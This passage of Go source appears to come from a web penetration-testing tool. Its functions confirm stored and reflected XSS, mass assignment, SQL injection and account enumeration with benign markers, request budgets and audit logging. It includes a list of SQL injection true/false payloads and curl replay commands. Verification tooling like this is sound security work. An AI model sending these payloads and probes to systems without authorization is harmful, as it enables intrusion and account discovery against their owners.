			sessions = "written and read as the same session " + la + ", so this shows the value renders, not that it crosses accounts"
		}
	}

	body, ctype, replayHead := writeBody(t.BodyJSON, field, marker)
	rec.Request = ProofRequest{Method: "POST", URL: t.URL, Note: "store " + marker + " in " + field + " as " + ctype + "; " + sessions}
	rec.Replay = "curl -sSi " + replayHead + " -d " + shQuote(body) + " " + shQuote(t.URL) + " && curl -sS " + shQuote(back)

	control, err := p.getWith(ctx, back, GetOptions{Headers: readerHdr})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the read-back page failed before the write: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: back, Note: "the read-back page before the write"}
	rec.ControlRes = proofResponse(control)
	if strings.Contains(control.Body, marker) || strings.Contains(control.Body, token) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the read-back page already contains the marker, so a write would prove nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	posted, err := p.getWith(ctx, t.URL, GetOptions{
		Method: http.MethodPost, Body: []byte(body),
		ContentType: ctype, Headers: writerHdr,
	})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the write failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Response = proofResponse(posted)
	if posted.Status >= 400 {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the target refused the write with %d, so nothing was stored", posted.Status)
		rec.Reversible, rec.ReversibleWhy = true, "the write was refused by the target"
		return rec, nil
	}

	first, err := p.getWith(ctx, back, GetOptions{Headers: readerHdr})
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the write was accepted and the read-back page could not be fetched: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "the marker was posted once; it is a tag with a random name and no script"
		return rec, nil
	}
	rec.BudgetUsed++
	if w := contextAround(first.Body, marker, 80); w != "" {
		rec.Response.Excerpt = w
	}
	raw := strings.Contains(first.Body, marker)
	esc := strings.Contains(first.Body, escaped)
	switch {
	case !raw && esc:
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the marker was stored but the page escaped it, so it is text and not script"
		rec.Reversible, rec.ReversibleWhy = true, "the marker was posted once; it is plain text in the page"
		return rec, nil
	case !raw:
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the marker did not appear on the read-back page, so it was stored and never rendered"
		rec.Reversible, rec.ReversibleWhy = true, "the marker was posted once and did not come back"
		return rec, nil
	}

	second, err := p.getWith(ctx, back, GetOptions{Headers: readerHdr})
	rec.BudgetUsed++
	if err != nil || !strings.Contains(second.Body, marker) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the marker rendered raw once and not on the repeat, so the page is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "the marker was posted once; it is plain text in the page"
		return rec, nil
	}
	context := contextAround(first.Body, marker, 60)
	both := ""
	if esc {
		both = "; the same page also shows it escaped in another place, so the raw one is the context that matters: " + contextAround(first.Body, escaped, 60)
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the marker posted in %s came back unescaped on %s twice, and that page did not contain it before the write; %s; raw context: %s%s",
		field, back, sessions, context, both)
	rec.Reversible, rec.ReversibleWhy = true, "one marker was posted; it is a tag with a random name and no script in it"
	return rec, nil
}

// writeBody builds the body a write class sends, in the shape the operator
// says the endpoint takes. A form post at a JSON API is not a test of the
// endpoint: it is a test of the wrong request.
func writeBody(asJSON bool, field, value string) (body, ctype, replayHead string) {
	if !asJSON {
		return url.Values{field: {value}}.Encode(), "application/x-www-form-urlencoded", ""
	}
	b, _ := json.Marshal(map[string]string{field: value})
	return string(b), "application/json", "-H " + shQuote("Content-Type: application/json")
}

// contextAround is the text around a match, so a record can say where the value
// rendered instead of only that it did.
func contextAround(body, needle string, n int) string {
	i := strings.Index(body, needle)
	if i < 0 {
		return ""
	}
	start := i - n
	if start < 0 {
		start = 0
	}
	end := i + len(needle) + n
	if end > len(body) {
		end = len(body)
	}
	return strings.Join(strings.Fields(body[start:end]), " ")
}

// proveMassAssign sends a field the form does not have and reads the object back.
// The post answering 200 is not the finding: the object has to change, and the
// record has to say what it was before.
func (p *Prover) proveMassAssign(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	back := strings.TrimSpace(t.Payload)
	if back == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.massassign needs the object url to read back (--payload), for example http://host/api/me")
	}
	field := strings.TrimSpace(t.Param)
	if field == "" {
		field = "role"
	}
	value := strings.TrimSpace(t.Canary)
	if value == "" {
		value = p.marker()
	}
	hdr := map[string]string{}
	if strings.TrimSpace(t.SessionA) != "" {
		v, err := readSession(t.SessionA)
		if err != nil {
			rec.Outcome = OutcomeRefused
			return rec, fmt.Errorf("proof: reading the session: %v", err)
		}
		hdr[v.header] = v.value
	}
	body, ctype, replayHead := writeBody(t.BodyJSON, field, value)
	rec.Request = ProofRequest{Method: "POST", URL: t.URL, Note: "send " + field + "=" + value + " as " + ctype + " and read " + back}
	rec.Replay = "curl -sSi " + replayHead + " -d " + shQuote(body) + " " + shQuote(t.URL) + " && curl -sS " + shQuote(back)

	before, err := p.getWith(ctx, back, GetOptions{Headers: hdr})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the object could not be read before the write: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: back, Note: "the object before the write"}
	rec.ControlRes = proofResponse(before)
	if strings.Contains(before.Body, value) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the object already had that value, so a change would prove nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	posted, err := p.getWith(ctx, t.URL, GetOptions{
		Method: http.MethodPost, Body: []byte(body),
		ContentType: ctype, Headers: hdr,
	})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the write failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Response = proofResponse(posted)
	if posted.Status >= 400 {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the target refused the write with %d, so nothing changed", posted.Status)
		rec.Reversible, rec.ReversibleWhy = true, "the write was refused by the target"
		return rec, nil
	}
	low := strings.ToLower(posted.Body)
	for _, word := range []string{"not allowed", "invalid", "unknown field", "rejected", "error"} {
		if strings.Contains(low, word) {
			rec.Outcome = OutcomeNoEffect
			rec.Observed = "the write was answered with 200 and an error body (" + word + "), so the field was refused"
			rec.Reversible, rec.ReversibleWhy = true, "the field was refused; nothing changed"
			return rec, nil
		}
	}

	first, err := p.getWith(ctx, back, GetOptions{Headers: hdr})
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the write was accepted and the object could not be read back: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "one field was posted; nothing else changed"
		return rec, nil
	}
	rec.BudgetUsed++
	if w := contextAround(first.Body, value, 80); w != "" {
		rec.Response.Excerpt = w
	}
	if !strings.Contains(first.Body, value) {
		rec.Outcome = OutcomeNoEffect
		if strings.Contains(posted.Body, value) {
			rec.Observed = "the field came back in the answer to the write and not on the object, so it was echoed and not stored"
		} else {
			rec.Observed = "the field was ignored: the object is unchanged"
		}
		rec.Reversible, rec.ReversibleWhy = true, "one field was posted and did not stick"
		return rec, nil
	}
	second, err := p.getWith(ctx, back, GetOptions{Headers: hdr})
	rec.BudgetUsed++
	if err != nil || !strings.Contains(second.Body, value) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the field appeared on the object once and not on the repeat, so the change is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "one field was posted; it did not stay"
		return rec, nil
	}
	was := contextAround(before.Body, field, 60)
	if was == "" {
		was = "the object had no " + field + " field before the write"
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the object at %s accepted %s=%s, which its form does not offer, and the object reads it back twice; before the write: %s", back, field, value, was)
	rec.Reversible, rec.ReversibleWhy = true, "one field was written; the record names the object and the value it was set to"
	return rec, nil
}

// proveEcho sends a token with HTML brackets in the parameter and looks for it
// coming back unescaped. The control is the same URL with the parameter left
// alone: a page that contains the token without us sending it proves nothing.
func (p *Prover) proveEcho(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	token := p.marker()
	payload := "<" + token + ">"
	escaped := "&lt;" + token + "&gt;"

	payloadURL := withParam(t.URL, t.Param, payload)
	// For an echo the honest baseline is the page as it is: the question is
	// whether the token is already there without us sending it.
	controlURL := t.URL
	if t.Value != "" {
		controlURL = withParam(t.URL, t.Param, t.Value)
	}

	control, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline, parameter left alone"}
		rec.Observed = "the baseline request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline, parameter left alone"}
	rec.ControlRes = proofResponse(control)

	if strings.Contains(control.Body, payload) || strings.Contains(control.Body, token) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the baseline already contains the token, so an echo would prove nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	first, err := p.get(ctx, payloadURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "token " + token}
		rec.Observed = "the payload request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "token " + token + " in " + t.Param}
	rec.Response = proofResponse(first)
	// The evidence a reader needs is the returned line carrying the value, not
	// the top of the body: keep a window around the token.
	if w := contextAround(first.Body, payload, 80); w != "" {
		rec.Response.Excerpt = w
	}
	rec.Replay = "curl -sS " + shQuote(payloadURL)

	if strings.Contains(first.Body, escaped) && !strings.Contains(first.Body, payload) {
		rec.Outcome = OutcomeNoEffect
		// The escaped token in the body is the evidence that the value is being
		// encoded now, so the excerpt is taken around it: a retest that calls
		// this a fix shows the reader what the fix looks like.
		if w := contextAround(first.Body, escaped, 80); w != "" {
			rec.Response.Excerpt = w
		}
		rec.Observed = "the token came back escaped, so the page does not reflect markup"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if !strings.Contains(first.Body, payload) {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the token did not come back at all"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	// The effect is there. Send it once more: a reflection that only happens
	// once is not something a report should call confirmed.
	second, err := p.get(ctx, payloadURL)
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the token came back unescaped once, and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if !strings.Contains(second.Body, payload) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the token came back unescaped once and not on the repeat, so the page is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the parameter %s came back inside the page with the brackets intact, twice, and the baseline without it did not contain it", t.Param)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
	return rec, nil
}

// proveDifferential sends the same request with one condition flipped. The
// effect is that the answer changes with the condition and matches the control
// when the condition is true, which is what separates a real injection from a
// page that answers differently to anything.
func (p *Prover) proveDifferential(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	base := t.Value
	if base == "" {
		base = "1"
	}
	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	control, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline"}
		rec.Observed = "the baseline request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline"}
	rec.ControlRes = proofResponse(control)

	// One guess is not a test. A query can wrap the value in quotes, in one or
	// two parentheses, in a comment, or in a double quote, and the same
	// true/false pair only differentiates in the context it was written for.
	// Each context gets its own pair, in order, and the class stops at the first
	// one that differentiates: the rest are never sent.
	tried := make([]string, 0, len(injectionContexts))
	for _, c := range injectionContexts {
		trueVal := base + c.truePayload
		falseVal := base + c.falsePayload
		trueURL := withParam(t.URL, t.Param, trueVal)
		falseURL := withParam(t.URL, t.Param, falseVal)

		isTrue, terr := p.get(ctx, trueURL)
		if terr != nil {
			// A day cap or a spent budget stops the run here; what was tried is
			// in the record either way.
			rec.Contexts = tried
			rec.Outcome = OutcomeRanOut
			rec.Observed = "the true-condition request failed after " + Plural(len(tried), "context", "contexts") + ": " + terr.Error()
			return rec, nil
		}
		rec.BudgetUsed++
		rec.Request = ProofRequest{Method: "GET", URL: trueURL, Note: "condition true (" + c.name + "): " + trueVal}
		rec.Response = proofResponse(isTrue)
		rec.Replay = "curl -sS " + shQuote(trueURL)

		isFalse, ferr := p.get(ctx, falseURL)
		if ferr != nil {
			rec.Contexts = tried
			rec.Outcome = OutcomeRanOut
			rec.Observed = "the false-condition request failed after " + Plural(len(tried), "context", "contexts") + ": " + ferr.Error()
			return rec, nil
		}
		rec.BudgetUsed++
		tried = append(tried, c.name)
		rec.Contexts = tried

		// The condition decides the answer when flipping 1=1 to 1=2 changes the
		// page in a way the payload text does not account for. Comparing hashes
		// alone is not enough: a page that echoes the value back also answers
		// differently for every payload, and that is a reflection, not an
		// injection. So the payload is taken out of both answers first, in the
		// three forms it can come back in, and what is left has to differ.
		trueHash, falseHash := proofResponse(isTrue).Hash, proofResponse(isFalse).Hash
		if trueHash != falseHash && differsBeyondEcho(isTrue.Body, isFalse.Body, trueVal, falseVal) {
			// Before claiming, check that the page is stable at all: the same
			// request twice has to give the same bytes. A page that mints a
			// token per request answers differently every time, and a
			// difference between the two conditions would then prove nothing.
			// This costs two requests, and only on the path that is about to
			// claim something.
			againTrue, terr2 := p.get(ctx, trueURL)
			if terr2 != nil {
				rec.Contexts = tried
				rec.Context = c.name
				rec.Outcome = OutcomeRanOut
				rec.Observed = "the repeat of the true condition failed: " + terr2.Error()
				return rec, nil
			}
			againFalse, ferr2 := p.get(ctx, falseURL)
			if ferr2 != nil {
				rec.Contexts = tried
				rec.Context = c.name
				rec.Outcome = OutcomeRanOut
				rec.Observed = "the repeat of the false condition failed: " + ferr2.Error()
				return rec, nil
			}
			rec.BudgetUsed += 2
			rec.Samples = append(rec.Samples,
				ProofSample{Kind: "repeat-true", URL: trueURL, Status: againTrue.Status, Millis: againTrue.Millis},
				ProofSample{Kind: "repeat-false", URL: falseURL, Status: againFalse.Status, Millis: againFalse.Millis})
			rec.Context = c.name
			if againTrue.Body != isTrue.Body || againFalse.Body != isFalse.Body {
				rec.Outcome = OutcomeInconclusive
				// Lengths alone are not enough: a per-request token keeps the
				// length and changes the bytes, and "66 bytes then 66 bytes"
				// reads like a contradiction unless the hashes are there too.
				rec.Observed = fmt.Sprintf("the page changes between two identical requests: on the %s context the true condition answered %d bytes with hash %s and then %d bytes with hash %s for the same request, and the false one %d bytes with hash %s then %d bytes with hash %s, so a difference between the two conditions cannot be told apart from the page's own noise. This is not a clean result either",
					c.name, isTrue.Length, shortHash(isTrue.Hash), againTrue.Length, shortHash(againTrue.Hash),
					isFalse.Length, shortHash(isFalse.Hash), againFalse.Length, shortHash(againFalse.Hash))
				return rec, nil
			}
			rec.Outcome = OutcomeConfirmed
			rec.Observed = fmt.Sprintf("the %s context differentiates: the true condition answered %d bytes and the false one %d bytes, and they still differ once the payload text is taken out of both; the two requests are identical except for the condition (baseline %d bytes)",
				c.name, proofResponse(isTrue).Length, proofResponse(isFalse).Length, rec.ControlRes.Length)
			rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
			return rec, nil
		}
	}
	rec.Outcome = OutcomeNoEffect
	rec.Observed = fmt.Sprintf("no context differentiated: tried %s (%d request(s)); one guess is not a test, so this is not a clean result",
		strings.Join(tried, ", "), rec.BudgetUsed)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
	return rec, nil
}

// identityParam reports whether a parameter name is the kind that names an
// account. It is a heuristic, and it is deliberately narrow: the cost of being
// wrong here is a stream of false positives on every search box, and the cost of
// being narrow is that a target with an unusual name for its login field is not
// checked by this class.
func identityParam(name string) bool {
	n := strings.ToLower(strings.TrimSpace(name))
	for _, want := range []string{"email", "mail", "user", "login", "account", "username"} {
		if strings.Contains(n, want) {
			return true
		}
	}
	return false
}

// answersAlike says two answers are the same once the value that was sent is
// taken out of each. It is the comparison the enumeration class rests on: the
// status has to match and the bodies have to be within a quarter and forty
// bytes of each other.
func answersAlike(a, b HTTPResult, valA, valB string) bool {
	if a.Status != b.Status {
		return false
	}
	ab := strings.ReplaceAll(a.Body, valA, "")
	bb := strings.ReplaceAll(b.Body, valB, "")
	delta := len(ab) - len(bb)
	if delta < 0 {
		delta = -delta
	}
	longer := len(ab)
	if len(bb) > longer {
		longer = len(bb)
	}
	return delta <= 40 || delta*4 <= longer
}

// proveEnumeration asks whether the page tells a real account from a made-up
// one. The known identity is the parameter's own value, which the operator or
// the row supplies: guessing which address exists would be guessing the answer.
//
// The comparison is deliberately conservative. A difference counts when the
// status differs, or when the body differs by more than a quarter and more than
// forty bytes after both answers are stripped of the value that was sent, and
// the known answer is repeated once to show the page is stable: a page that
// mints a token per request answers differently every time, and that is noise,
// not enumeration.
func (p *Prover) proveEnumeration(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	known := strings.TrimSpace(t.Value)
	if known == "" {
		rec.Outcome = OutcomeRefused
		rec.Observed = "proof.enum needs an identity known to exist, so pass the parameter's own value (for example --value admin@example.com): guessing which address exists would be guessing the answer"
		return rec, fmt.Errorf("%s", rec.Observed)
	}
	// An identity parameter, or nothing. A search box answers a real term and a
	// made-up one differently because it is a search box, and calling that
	// enumeration would turn every content-bearing parameter into a finding. The
	// claim is narrower than that: this parameter names an account, and the page
	// tells a real account from a made-up one.
	if !identityParam(t.Param) {
		rec.Outcome = OutcomeRefused
		rec.Observed = fmt.Sprintf("proof.enum is for a parameter that names an identity, and %q is not one of them: a search box answering a real term and a made-up one differently is not enumeration", t.Param)
		return rec, fmt.Errorf("%s", rec.Observed)
	}
	// Two made-up identities, not one. A page that answers both of them
	// identically and answers the real one differently is telling accounts
	// apart. A page where the two made-up answers differ too is reflecting
	// whatever it was given, and that is not a finding.
	bogus := "eino" + p.marker()
	bogus2 := "eino" + p.marker()
	if at := strings.LastIndex(known, "@"); at >= 0 {
		bogus += known[at:]
		bogus2 += known[at:]
	}
	knownURL := withParam(t.URL, t.Param, known)
	bogusURL := withParam(t.URL, t.Param, bogus)

	real1, err := p.get(ctx, knownURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the known identity request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Request = ProofRequest{Method: "GET", URL: knownURL, Note: "an identity known to exist"}
	rec.Response = proofResponse(real1)
	rec.Replay = "curl -sS " + shQuote(knownURL)

	fake, err := p.get(ctx, bogusURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the made-up identity request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: bogusURL, Note: "a made-up identity of the same shape"}
	rec.ControlRes = proofResponse(fake)

	// The second made-up identity, so the two can be compared with each other.
	fake2, err := p.get(ctx, withParam(t.URL, t.Param, bogus2))
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the second made-up identity request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Samples = append(rec.Samples, ProofSample{Kind: "second-made-up", URL: withParam(t.URL, t.Param, bogus2), Status: fake2.Status, Millis: fake2.Millis})
	if answersAlike(fake, fake2, bogus, bogus2) == false {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("two made-up identities are answered differently from each other (status %d with %d bytes and status %d with %d bytes), so the page reflects whatever it is given and nothing here tells a real account from a made-up one",
			fake.Status, fake.Length, fake2.Status, fake2.Length)
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
		return rec, nil
	}
	differs := !answersAlike(real1, fake, known, bogus)
	if !differs {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the page answers a known identity and a made-up one alike: status %d against %d, %d bytes against %d bytes, so nothing here tells an account that exists from one that does not",
			real1.Status, fake.Status, real1.Length, fake.Length)
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
		return rec, nil
	}

	// Before claiming, the known answer is asked for a second time: a page that
	// answers differently to the same request cannot support a claim about two
	// different requests.
	real2, err := p.get(ctx, knownURL)
	if err != nil {
		rec.Outcome = OutcomeRanOut
		rec.Observed = "the repeat of the known identity failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Samples = append(rec.Samples, ProofSample{Kind: "repeat-known", URL: knownURL, Status: real2.Status, Millis: real2.Millis})
	if real2.Body != real1.Body {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the page changes between two identical requests: %d bytes with hash %s and then %d bytes with hash %s, so a difference between a real and a made-up identity cannot be told apart from the page's own noise",
			real1.Length, shortHash(real1.Hash), real2.Length, shortHash(real2.Hash))
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("a known identity and a made-up one are answered differently and the page is stable: status %d with %d bytes for the identity that exists, status %d with %d bytes for the one that does not, and the same request twice gave identical bytes",
		real1.Status, real1.Length, fake.Status, fake.Length)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
	return rec, nil
}

// injectionContext is one common way a query wraps the value, with the same
// true/false pair written for it.
type injectionContext struct {
	name, truePayload, falsePayload string
}

// injectionContexts is the ordered set. The bare quote is first because it is
// the most common, and the run stops at the first context that differentiates.
var injectionContexts = []injectionContext{
	{"quote", "' AND '1'='1", "' AND '1'='2"},
	{"paren2", "')) OR 1=1--", "')) OR 1=2--"},
	{"paren1", "') OR 1=1--", "') OR 1=2--"},
	{"dquote", "\" OR \"1\"=\"1", "\" OR \"1\"=\"2"},
	{"numeric", " AND 1=1", " AND 1=2"},
}

// baselineURL is the control request. It carries the parameter's original value
// when one was given, because a bare URL is a different page on most targets: a
// baseline that answers like the failing case turns a real injection into
// "no effect". With no value and no parameter in the URL there is no baseline,
// and the proof is refused rather than reported as nothing found.
func baselineURL(t ProofTarget) (string, error) {
	u, err := url.Parse(t.URL)
	if err != nil {
		return "", fmt.Errorf("proof: %q is not a url", t.URL)
	}
	q := u.Query()
	if t.Value != "" {
		q.Set(t.Param, t.Value)
		u.RawQuery = q.Encode()
		return u.String(), nil
	}
	if _, ok := q[t.Param]; ok {
		return t.URL, nil
	}
	return "", fmt.Errorf("proof: %s is not in %s and no value was given for the baseline; pass the parameter's original value so the control is the same page", t.Param, t.URL)
}

func (p *Prover) get(ctx context.Context, raw string) (HTTPResult, error) {
	return p.getWith(ctx, raw, GetOptions{})
}

// getWith is the same one-request step with the options a class needs. The
// budget and the audit callback are in one place so no class can bypass them.
func (p *Prover) getWith(ctx context.Context, raw string, opts GetOptions) (HTTPResult, error) {
	budget := p.budget
	if budget <= 0 {
		budget = ProofBudget
	}
	if p.used >= budget {
		return HTTPResult{}, fmt.Errorf("proof budget of %d requests is spent", budget)
	}
	// DailyLeft is zero unless the caller has a day cap to enforce: zero means
	// no cap, and a caller with nothing left refuses before it builds a prover.
	if p.DailyLeft > 0 && p.used >= p.DailyLeft {
		p.StoppedByDayCap = true
		return HTTPResult{}, fmt.Errorf("%w: the day's request cap is spent", ErrDailyBudget)
	}
	r, err := p.Get.GetWith(ctx, raw, opts)
	if err == nil {
		p.used++
	}
	if p.OnRequest != nil {
		p.seqs = append(p.seqs, p.OnRequest("GET", raw, r.Status, r.Length, r.Millis, err))
	}
	return r, err
}

// ErrDailyBudget is returned when the engagement's day cap stops a request
// before it is sent. It is a refusal, not a failed request: nothing left the
// process.
var ErrDailyBudget = errors.New("daily request budget spent")

// BudgetUsed is how many requests this prover has sent. The tool sets it from
// the record so a budget that ran out says so.
func (p *Prover) BudgetUsed() int { return p.used }

// differsBeyondEcho takes the payload out of both answers, in the raw, the
// URL-encoded and the HTML-escaped form it can come back in, and says whether
// what is left differs. A page that only echoes the value leaves two identical
// bodies behind; a page whose answer is decided by the condition does not.
func differsBeyondEcho(trueBody, falseBody, trueVal, falseVal string) bool {
	strip := func(body, val string) string {
		// Unescape first. Pages escape a reflected value their own way: Go
		// writes &#39; and Python's html.escape writes &#x27; for the same quote,
		// and a strip that only knows one of them silently fails on the other
		// and calls a reflected page injectable.
		body = html.UnescapeString(body)
		forms := []string{val, url.QueryEscape(val), strings.ReplaceAll(val, " ", "+")}
		for _, f := range forms {
			if f != "" {
				body = strings.ReplaceAll(body, f, "\x00VALUE\x00")
			}
		}
		return body
	}
	return strip(trueBody, trueVal) != strip(falseBody, falseVal)
}

// ProofText renders a proof record as the lines an operator reads. The CLI and
// the tool both print this and nothing else, so a field cannot exist in one
// printer and be missing from the other.
func ProofText(header string, rec ProofRecord, class string) string {
	var b strings.Builder
	b.WriteString(header + "\n")
	fmt.Fprintf(&b, "  outcome:  %s\n", rec.Outcome)
	fmt.Fprintf(&b, "  %s\n", rec.Observed)
	if len(rec.Contexts) > 0 {
		hit := ""
		if rec.Context != "" {
			hit = " (differentiated: " + rec.Context + ")"
			if rec.Outcome == OutcomeInconclusive {
				// It differentiated and it is inconclusive are both true, but
				// printed as "differentiated" alone it reads as a hit. Say why
				// in the same breath.
				hit = " (differentiated, then unstable: " + rec.Context + ")"
			}
		}
		fmt.Fprintf(&b, "  contexts tried: %s%s\n", strings.Join(rec.Contexts, ", "), hit)
	}
	fmt.Fprintf(&b, "  baseline: %d, %d bytes, hash %s\n", rec.ControlRes.Status, rec.ControlRes.Length, rec.ControlRes.Hash)
	fmt.Fprintf(&b, "  payload:  %d, %d bytes, hash %s\n", rec.Response.Status, rec.Response.Length, rec.Response.Hash)
	for _, sm := range rec.Samples {
		fmt.Fprintf(&b, "  sample:   %-13s %d, %dms\n", sm.Kind, sm.Status, sm.Millis)
	}
	for _, line := range rec.Measured {
		fmt.Fprintf(&b, "  measured: %s\n", line)
	}
	fmt.Fprintf(&b, "  budget:   %d of %s\n", rec.BudgetUsed, Plural(BudgetFor(class), "request", "requests"))
	if len(rec.AuditSeqs) > 0 {
		ns := make([]string, 0, len(rec.AuditSeqs))
		for _, n := range rec.AuditSeqs {
			ns = append(ns, fmt.Sprint(n))
		}
		fmt.Fprintf(&b, "  audit:    seq %s\n", strings.Join(ns, ", "))
	}
	if rec.CanaryPath != "" {
		fmt.Fprintf(&b, "  canary:   %s (this tool wrote one file to the target for this read, and removed it; both are in the chain)\n", rec.CanaryPath)
	}
	fmt.Fprintf(&b, "  replay:   %s\n", rec.Replay)
	return b.String()
}

func proofResponse(r HTTPResult) ProofResponse {
	sum := sha256.Sum256([]byte(r.Body))
	return ProofResponse{
		Status: r.Status, Length: r.Length, Hash: hex.EncodeToString(sum[:]),
		Excerpt: excerpt(r.Body), Millis: r.Millis, Headers: r.Headers, Redirects: r.Redirects,
	}
}

// excerpt is a short window around the first non-empty line, so the record
// shows what the page looked like without carrying the whole body.
func excerpt(body string) string {
	b := strings.TrimSpace(body)
	if len(b) > 200 {
		b = b[:200] + "…"
	}
	return b
}

func withParam(raw, param, value string) string {
	u, err := url.Parse(raw)
	if err != nil {
		return raw
	}
	q := u.Query()
	q.Set(param, value)
	u.RawQuery = q.Encode()
	return u.String()
}

// marker is the token a class plants in the target. It is random unless the
// prover was given one, which is how a retest replays the same request.
func (p *Prover) marker() string {
	if p.Token != "" {
		return p.Token
	}
	return "eino" + randomToken(6)
}

func randomToken(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return "eino000000"
	}
	return hex.EncodeToString(b)[:n]
}

func shQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// proveBOLA asks whether a record belonging to someone else came back to a
// request that should not have seen it. Readable is not leaked: most of a web
// app is readable on purpose, so four things have to hold before this class
// claims anything.
//
//  1. the request that should not see the object answers 200 with a body;
//  2. the object is not public: an anonymous request does not get the same body;
//  3. the body carries the owner identifier, and it is the victim's;
//  4. an id that cannot exist answers something different, so the endpoint is
//     not simply answering every id with the same page.
//
// A body with no owner identifier is inconclusive, never a finding: nothing in
// the answer ties the record to a victim, and that rule is what stops this
// class firing on every public catalogue that happens to carry a seller id.
func (p *Prover) proveBOLA(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	victim := strings.TrimSpace(t.Value)
	if victim == "" {
		victim = lastPathSegment(t.URL)
	}
	if victim == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.bola needs the victim's identifier: pass --value, or put it in the path")
	}
	hdr := map[string]string{}
	var sess session
	if strings.TrimSpace(t.SessionA) != "" {
		v, err := readSession(t.SessionA)
		if err != nil {
			rec.Outcome = OutcomeRefused
